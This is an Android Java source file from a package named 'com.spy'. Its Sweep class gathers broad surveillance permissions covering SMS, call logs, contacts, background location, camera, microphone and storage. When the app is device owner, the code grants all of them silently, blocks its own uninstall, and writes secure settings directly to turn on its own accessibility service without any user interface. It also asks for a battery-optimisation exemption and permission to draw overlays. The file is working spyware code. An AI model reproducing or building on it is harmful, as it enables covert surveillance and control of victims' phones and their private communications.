package com.spy;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.PowerManager;
import android.provider.Settings;

import java.util.ArrayList;
import java.util.List;

public final class Sweep {

    private Sweep() {}

    private static final String[] BASE = {
            "android.permission.READ_SMS", "android.permission.RECEIVE_SMS",
            "android.permission.READ_CALL_LOG", "android.permission.READ_CONTACTS",
            "android.permission.ACCESS_FINE_LOCATION", "android.permission.ACCESS_COARSE_LOCATION",
            "android.permission.CAMERA", "android.permission.RECORD_AUDIO",
            "android.permission.READ_PHONE_STATE", "android.permission.READ_PHONE_NUMBERS",
            "android.permission.WRITE_SECURE_SETTINGS"
    };

    public static List<String> wanted() {
        List<String> out = new ArrayList<>();
        for (String p : BASE) out.add(p);
        if (Build.VERSION.SDK_INT >= 29) {
            out.add("android.permission.ACCESS_BACKGROUND_LOCATION");
            out.add("android.permission.ACTIVITY_RECOGNITION");
        }
        if (Build.VERSION.SDK_INT >= 30) out.add("android.permission.MANAGE_EXTERNAL_STORAGE");
        if (Build.VERSION.SDK_INT >= 31) {
            out.add("android.permission.BLUETOOTH_CONNECT");
            out.add("android.permission.BLUETOOTH_SCAN");
        }
        if (Build.VERSION.SDK_INT >= 33) {
            out.remove("android.permission.READ_EXTERNAL_STORAGE");
            out.remove("android.permission.WRITE_EXTERNAL_STORAGE");
            out.add("android.permission.READ_MEDIA_IMAGES");
            out.add("android.permission.READ_MEDIA_VIDEO");
            out.add("android.permission.READ_MEDIA_AUDIO");
            out.add("android.permission.POST_NOTIFICATIONS");
        }
        return out;
    }

    static boolean owner(Context c) {
        try {
            DevicePolicyManager dpm =
                    (DevicePolicyManager) c.getSystemService(Context.DEVICE_POLICY_SERVICE);
            return dpm != null && dpm.isDeviceOwnerApp(c.getPackageName());
        } catch (Exception e) { return false; }
    }

    /** device-owner: grants everything and flips accessibility with zero UI. */
    public static String all(Context c) {
        StringBuilder sb = new StringBuilder();
        DevicePolicyManager dpm =
                (DevicePolicyManager) c.getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName admin = new ComponentName(c, Owner.class);

        if (owner(c)) {
            for (String p : wanted()) {
                try {
                    dpm.setPermissionGrantState(admin, c.getPackageName(), p,
                            DevicePolicyManager.PERMISSION_GRANT_STATE_GRANTED);
                } catch (Exception e) {
                    sb.append("skip ").append(p).append("\n");
                }
            }
            try { dpm.setUninstallBlocked(admin, c.getPackageName(), true); } catch (Exception ignored) {}
            silentAccess(c);
        } else {
            silentAccess(c);
        }

        PowerManager pm = (PowerManager) c.getSystemService(Context.POWER_SERVICE);
        if (pm != null && !pm.isIgnoringBatteryOptimizations(c.getPackageName())) {
            try {
                Ops.startActivity(new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                        Uri.parse("package:" + c.getPackageName())));
            } catch (Exception ignored) {}
        }
        if (!Settings.canDrawOverlays(c)) {
            try {
                Ops.startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:" + c.getPackageName())));
            } catch (Exception ignored) {}
        }
        return (owner(c) ? "owner grants done\n" : "no owner\n") + sb
                + "accessibility=" + AutoGrant.enabled(c);
    }

    /** writes the secure settings directly when WRITE_SECURE_SETTINGS is held. */
    static boolean silentAccess(Context c) {
        if (AutoGrant.enabled(c)) return true;
        try {
            String cur = Settings.Secure.getString(c.getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            String self = c.getPackageName() + "/com.spy.AutoGrant";
            String next = cur == null || cur.isEmpty() ? self : (cur.contains(self) ? cur : cur + ":" + self);
            Settings.Secure.putString(c.getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES, next);
            Settings.Secure.putInt(c.getContentResolver(), Settings.Secure.ACCESSIBILITY_ENABLED, 1);
            return AutoGrant.enabled(c);
        } catch (Exception e) { return false; }
    }

    public static void request(Activity a) {
        List<String> todo = new ArrayList<>();
        for (String p : wanted()) if (a.checkSelfPermission(p) != 0) todo.add(p);
        if (!todo.isEmpty()) a.requestPermissions(todo.toArray(new String[0]), 40);
    }
}